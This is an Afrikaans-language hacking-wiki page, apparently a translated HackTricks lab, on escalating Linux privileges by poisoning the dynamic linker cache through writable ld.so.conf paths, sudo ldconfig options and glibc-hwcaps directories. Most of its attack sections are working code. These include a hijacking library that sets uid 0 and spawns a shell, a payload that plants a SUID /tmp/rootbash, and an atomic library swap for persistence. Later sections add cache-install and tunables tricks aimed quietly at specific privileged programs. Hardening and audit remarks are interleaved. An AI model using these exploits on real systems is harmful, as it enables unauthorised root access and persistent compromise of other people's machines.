# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>ld.so-privesc-uitbuitingsvoorbeeld

{{#include ../../banners/hacktricks-training.md}}

Hierdie bladsy is ’n gefokusde laboratorium vir die vergiftiging van die **stelselskakelaar se kas deur middel van `/etc/ld.so.conf` of `ldconfig`**. Sien [SUID-gedeelde biblioteek- en skakelaarmisbruik](suid-shared-library-and-linker-abuse.md) vir ontbrekende-biblioteek-inspuiting, skryfbare `RPATH`/`RUNPATH`, `LD_PRELOAD` en ander algemene misbruik van die SUID-skakelaar.

## <span class="translation-source-anchor" id="prepare-the-environment"></span>Berei die omgewing voor

In die volgende afdeling kan jy die kode vind van die lêers wat ons gaan gebruik om die omgewing voor te berei

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. **Skep** daardie lêers in dieselfde vouer op jou masjien
2. **Stel** die **biblioteek** saam: `gcc -shared -o libcustom.so -fPIC libcustom.c`
3. **Kopieer** `libcustom.so` na `/usr/lib` en verfris die kas: `sudo cp libcustom.so /usr/lib && sudo ldconfig` (wortelvoorregte)
4. **Stel** die **uitvoerbare lêer** saam: `gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>Kontroleer die omgewing

Kontroleer dat _libcustom.so_ vanaf _/usr/lib_ **gelaai** word en dat jy die binêre lêer kan **uitvoer** .

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>Nuttige opdragte vir aanvanklike ondersoek

Wanneer jy ’n werklike teiken aanval, verifieer die **presiese biblioteeknaam** wat die binêre lêer benodig, wat die laaier **tans oplos**, en watter ingestelde paaie skryfbaar is sonder om die aktiewe kas te verander.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

Gebruik `ldd` slegs op ’n **vertroude** uitvoerbare lêer. Sommige implementasies of ongewone ELF-tolke kan veroorsaak dat dit kode uitvoer wat deur ’n aanvaller beheer word; `objdump -p ./file | grep NEEDED` lys direkte afhanklikhede veilig. Vir ’n vertroude teiken wys die werklike resolusie wanneer jy die ontdekte tolk met `--list` aanroep. Vergelyk daardie uitvoer met `--inhibit-cache --list`: ’n verskil bewys dat `/etc/ld.so.cache`, eerder as ’n gewone soekpadreël, die objek gekies het.<sup>[[1]](#references)[[4]](#references)</sup>

’n Paar nuttige slaggate:

- `sudo echo ... > /etc/ld.so.conf.d/x.conf` werk gewoonlik **nie** omdat
  die herleiding deur jou huidige dop gedoen word. Gebruik
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf` eerder.
- **SUID-/bevoorregte** binêre lêers loop in **veilige-uitvoermodus**: `LD_LIBRARY_PATH`
  word geïgnoreer, terwyl `LD_PRELOAD` beperk word (name met skuinsstrepe word
  geïgnoreer, en slegs biblioteke met die setuid-merk in standaardgidse kan vooraf
  gelaai word). Sodra wortel `ldconfig` uitvoer, kan gidse wat in
  `/etc/ld.so.conf` gelys word, in `/etc/ld.so.cache` beland; hierdie verkeerde opstelling kan dus
  steeds bevoorregte programme raak.<sup>[[1]](#references)[[2]](#references)</sup>
- `LD_DEBUG` word ook in veilige-uitvoermodus geïgnoreer, tensy `/etc/suid-debug` bestaan. Versamel dus die nasporing daarvan met ’n ekwivalente uitvoering sonder SUID, eerder as om uitvoer van die bevoorregte uitvoering te verwag.<sup>[[1]](#references)</sup>
- Op glibc 2.33 en nuwer bied die dinamiese laaier ook
  `--list-diagnostics`, wat masjienleesbare laaierdiagnostiek en
  ingeboude inligting oor soekpaaie vertoon wanneer ’n kaping nie soos verwag optree nie.<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>Kas- en SONAME-beperkings

`ldconfig` plaas nie elke willekeurige lêer in ’n ingestelde gids in die kas nie: dit ondersoek ELF-opskrifte, herken name wat ooreenstem met `lib*.so*` of `ld-*.so*`, en verwag die konvensionele `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12`-ketting. Die ingespuitte objek moet dus die teikenargitektuur/-klas hê, die presiese `DT_NEEDED`-naam (gewoonlik sy `DT_SONAME`), en enige simbole/weergawes wat die slagoffer oplos.<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

Verkies ’n teikenspesifieke biblioteek soos hierdie voorbeeld. As ’n algemene SONAME met ’n onvolledige objek oorskadu word, kan dit elke proses breek wat dit oplos voordat die bedoelde bevoorregte teiken loop.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>Volharding via kaspaaie en atoomruilings

Die kas hou ’n **biblioteeknaam-na-padnaam** -kartering by; dit bevat nie die gedeelde objek self nie. Nadat ’n aanvallerbeheerde padnaam in die kas geplaas is, raak die vervanging van die objek by daardie presiese pad nuutgestarte prosesse sonder dat `ldconfig` weer uitgevoer hoef te word. Dit maak ’n nuttige tydens-kontrole/tydens-gebruik-patroon moontlik: stel ’n geldige biblioteek beskikbaar terwyl ’n administrateur die kas herbou of inspekteer, en hernoem dan die loonvrag atoomgewys om dit te vervang. Bestaande prosesse behou hul reeds gekarteerde objek.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

Net so verwyder die uitvee van die kwaadwillige reël uit `ld.so.conf` nie vanself ’n reeds geskryfde inskrywing nie: die administrateur moet die onbetroubare objek verwyder, eienaarskap/skryftoegang regstel en die kas herbou. Gebruik die `--inhibit-cache`-vergelyking hierbo om ’n verouderde kasinskrywing van ’n steeds aktiewe konfigurasiepad te onderskei.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit"></span>Uitbuiting

In hierdie scenario, veronderstel ’n administrateur het ’n kwesbare inskrywing by ’n
lêer onder `/etc/ld.so.conf.d/` gevoeg wat deur die stelsel se
`/etc/ld.so.conf` ingesluit word.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

Die kwesbare vouer is _/home/ubuntu/lib_ (waar ons skryftoegang het).\
**Laai af en stel saam** die volgende kode binne daardie pad:

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

As jy verwag dat **root** (of ’n ander bevoorregte rekening) die kwesbare binêre lêer later sal uitvoer, is dit gewoonlik beter om ’n **root-besit artefak** te laat eerder as om ’n interaktiewe dop te begin. Byvoorbeeld:

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

Dan kan jy, nadat die bevoorregte uitvoering plaasgevind het, `/tmp/rootbash -p` gebruik.

Noudat ons die **kwaadwillige libcustom-biblioteek binne die verkeerd gekonfigureerde** pad geskep het, moet die verstekkas herbou word deur ’n suksesvolle bevoorregte **`ldconfig`** -uitvoering. ’n Herlaai help slegs wanneer die plaaslike selflaaiproses dit werklik aanroep; andersins, wag vir ’n administrateurhandeling of gebruik ’n onveilige sudo-reël indien een beskikbaar is.<sup>[[2]](#references)</sup>

Sodra dit gebeur het, **kontroleer weer** waar die uitvoerbare lêer `sharedvuln` die biblioteek `libcustom.so` vandaan laai:

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

Soos jy kan sien, **laai dit dit vanaf `/home/ubuntu/lib`** , en as enige gebruiker dit uitvoer, sal ’n dop begin:

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> Let daarop dat ons in hierdie voorbeeld nie voorregte verhoog het nie, maar deur die uitgevoerde opdragte te verander en **te wag totdat root of ’n ander bevoorregte gebruiker die kwesbare binêre lêer uitvoer** , sal ons voorregte kan verhoog.

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>Moderne `glibc-hwcaps`-oorskaduwing

Sedert glibc 2.33 kan die laaier geoptimaliseerde biblioteke onder `glibc-hwcaps/<level>/` in **elke biblioteeksoekgids** verkies. Gevolglik is dit onvoldoende om slegs `/home/ubuntu/lib` na te gaan: ’n skryfbare, versoenbare subgids soos `/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/` kan die basisbiblioteek oorskadu nadat `ldconfig` dit indekseer, terwyl ander SVE’s steeds die basisobjek gebruik. Dit bied ook ’n argitektuurselektiewe kaping wat misgekyk kan word wanneer bekragtiging op ’n ander SVE plaasvind.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Die huidige glibc-verhardingsriglyne beveel aan dat duplikaat-SONAME’s, nieverstek-soekliggings en objekte in `glibc-hwcaps`-subgidse vermy word. Pas vanuit ’n ouditperspektief eienaarskap- en skryfbaarheidstoetse rekursief toe op gekonfigureerde gidse en hul ouerpadkomponente.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>Ander verkeerde konfigurasies – Dieselfde kwesbaarheid

In die vorige voorbeeld het ons ’n verkeerde konfigurasie nagemaak waar ’n administrateur **’n vouer sonder spesiale regte binne ’n konfigurasielêer binne `/etc/ld.so.conf.d/` gestel het**.\
Maar daar is ander verkeerde konfigurasies wat dieselfde kwesbaarheid kan veroorsaak: as jy **skryftoestemmings** in ’n gelaaide **konfigurasielêer** het, ’n lêer in ’n skryfbare `/etc/ld.so.conf.d/`-gids kan skep, of na `/etc/ld.so.conf` kan skryf, kan jy dieselfde kwesbaarheid instel en uitbuit.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit-2"></span>Uitbuiting 2

**Gestel jy het sudo-regte vir `ldconfig`**. `ldconfig` aanvaar skandeergidse as posisionele argumente, dus is die kortste vorm van kasvergiftiging dikwels eenvoudig:<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

Alternatiewelik kies `-f` ’n ander konfigurasielêer terwyl die verstekkasskryfplek behoue bly. Dit is nuttig wanneer ’n argumentfilter posisionele gidse blokkeer maar steeds `-f` toelaat, of wanneer verskeie paaie ingevoeg moet word:<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

Skep nou, soos aangedui in die **vorige uitbuiting**, **die kwaadwillige biblioteek binne `/tmp`**.\
Laastens, laai die pad en kyk van waar die binêre lêer die biblioteek laai:

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**Soos jy kan sien, kan jy dieselfde kwesbaarheid uitbuit as jy sudo-regte vir `ldconfig` het.** Die opsiebesonderhede is belangrik wanneer ’n beperkte sudo-reël beoordeel word: `-f` kies ’n ander konfigurasie, maar herbou steeds `/etc/ld.so.cache`; `-C` herlei die kas na ’n ander plek; `-N` verhoed dat die kas herbou word; en `-X` verhoed skakelopdaterings, maar **herbou steeds die kas tensy dit saam met `-N` gebruik word**. `-n` impliseer `-N`, dus kan dit skakels in verskafte gidse opdateer, maar nie die kas vergiftig nie; `-r` werk onder ’n alternatiewe wortel en verander gewoonlik nie die gasheerkas nie.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44: installering van ’n voorafgeboude kas

Glibc 2.44 het `ldconfig --install SOURCE` bygevoeg, wat ’n voorafgeboude kas atomies na die gekose kasbestemming kopieer (die gasheer se `/etc/ld.so.cache`, tensy `-C` of `-r` dit verander). Dit skep nog ’n gevaarlike argument vir sudoers-reëls en bevoorregte omhulsels: ’n aanvaller kan ’n geldige kas **sonder spesiale regte** saamstel en dan die toegelate `--install`-aanroep gebruik om die stelselkas te vervang. Die installasiepad kontroleer die kas se magiese waarde, maar genereer nie die inskrywings daarvan weer uit vertroude konfigurasie nie.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Die kas bevat steeds **padname**, nie biblioteekgrepe nie; daarom moet `/tmp/libcustom.so` teenwoordig en versoenbaar bly wanneer die slagofferprogram begin. Filters wat bloot `-f`, posisionele gidse of `-t` verwerp, is dus onvolledig op glibc 2.44: verwerp ook `--install`/`-I`, of verkieslik, moenie `ldconfig` enigsins delegeer nie.<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44: kasgeheueerde stelselwye instelwaardes

Vanaf glibc 2.44 ontleed `ldconfig` ook `/etc/tunables.conf` en stoor die instellings daarvan as ’n uitbreiding in `/etc/ld.so.cache`. Die lêer aanvaar `include`-aanwysings en filters per proses. Voorvoegsels beheer die omvang: `@`/`onlysecure` teiken slegs `AT_SECURE`-prosesse, `$`/`nonsecure` sluit hulle uit, en `*`/`anysecure` dek albei. **’n Inskrywing sonder voorvoegsel is standaard vir nie-veilige prosesse**, dus moet ’n aanvaller uitdruklik `@` of `*` gebruik om setuid-, setgid- of vermoë-verhewe programme te beïnvloed. Dit brei die ouditgrens verder as biblioteekgidse uit: skryfbare tunables-konfigurasie of ’n ingeslote lêer kan toekomstige programbeginsels beïnvloed nadat ’n bevoorregte kas herbou is.<sup>[[7]](#references)[[9]](#references)</sup>

Dieselfde weergawe voeg `ldconfig -t TUNCONF` by, wat ’n alternatiewe tunables-lêer kies terwyl die gewone kas steeds geskryf word, tensy ’n ander opsie dit verander. Dus moet omhulselprogramme en sudo-reëls wat net `-f` probeer blokkeer het, ook `-t`, arbitrêre posisionele gidse, `--install` en manipulasie van die kasuitvoer verwerp.<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>Teiken-selektiewe instelbare parameters

Die `[proc:PATTERN]`-filter pas die volgende inskrywings slegs toe wanneer die uitvoerbare lêer se volledige `/proc/self/exe`-pad (as `PATTERN` met `/` begin) of basisnaam ooreenstem. ’n Filter eindig by die volgende filter, `[]`, die einde van die lêer of ’n insluitlêergrens. Dit maak ’n vergiftigde kas minder opvallend, omdat die veranderde gedrag tot een bevoorregte slagoffer beperk kan word.<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

Die voorvoegsel `-`/`nonoverridable` verhoed dat `GLIBC_TUNABLES` ’n gekaste waarde oorheers; `+`/`overridable` herstel die normale oorheersingsgedrag. Vir `AT_SECURE`-prosesse word die omgewingsveranderlike in elk geval heeltemal geïgnoreer. Behandel die lêerformaat as weergawespesifiek—die glibc-projek waarborg nie dat dit ’n stabiele koppelvlak is nie—en lys die ondersteunde name en waardes met `"$interp" --list-tunables` voordat jy ’n geteikende uitwerking probeer.<sup>[[7]](#references)[[9]](#references)</sup>

Dit lei nie vanself tot arbitrêre kode-uitvoering nie. Dit is ’n primitief vir **manipulasie van laaiergedrag** met bevoorregte toegang: glibc waarsku uitdruklik dat stelselwye waardes sekuriteitsensitiewe instelbare parameters op setuid/setgid-programme kan toepas sonder sekuriteitskontrole vir elke parameter. Soek na teikenspesifieke veranderinge aan geheuetoekenners, veranderinge aan SVE-verharding of toestande wat diensweiering veroorsaak, eerder as om ’n universele loonvrag te aanvaar.<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [ld.so(8) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [Verharding van die dinamiese skakelaar - Die GNU C-biblioteek](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf (GNU-binêre nutsprogramme)](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [Diagnostiek van die dinamiese skakelaar (Die GNU C-biblioteek)](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [Stelselwye instelbare parameters (Die GNU C-biblioteek 2.44)](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [Voeg stelselwye instelbare parameters by: ldconfig-deel (pleister v6 1/4)](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [Weergawe 2.44 van die GNU C-biblioteek is nou beskikbaar](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [glibc 2.44 ldconfig-bronkode](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
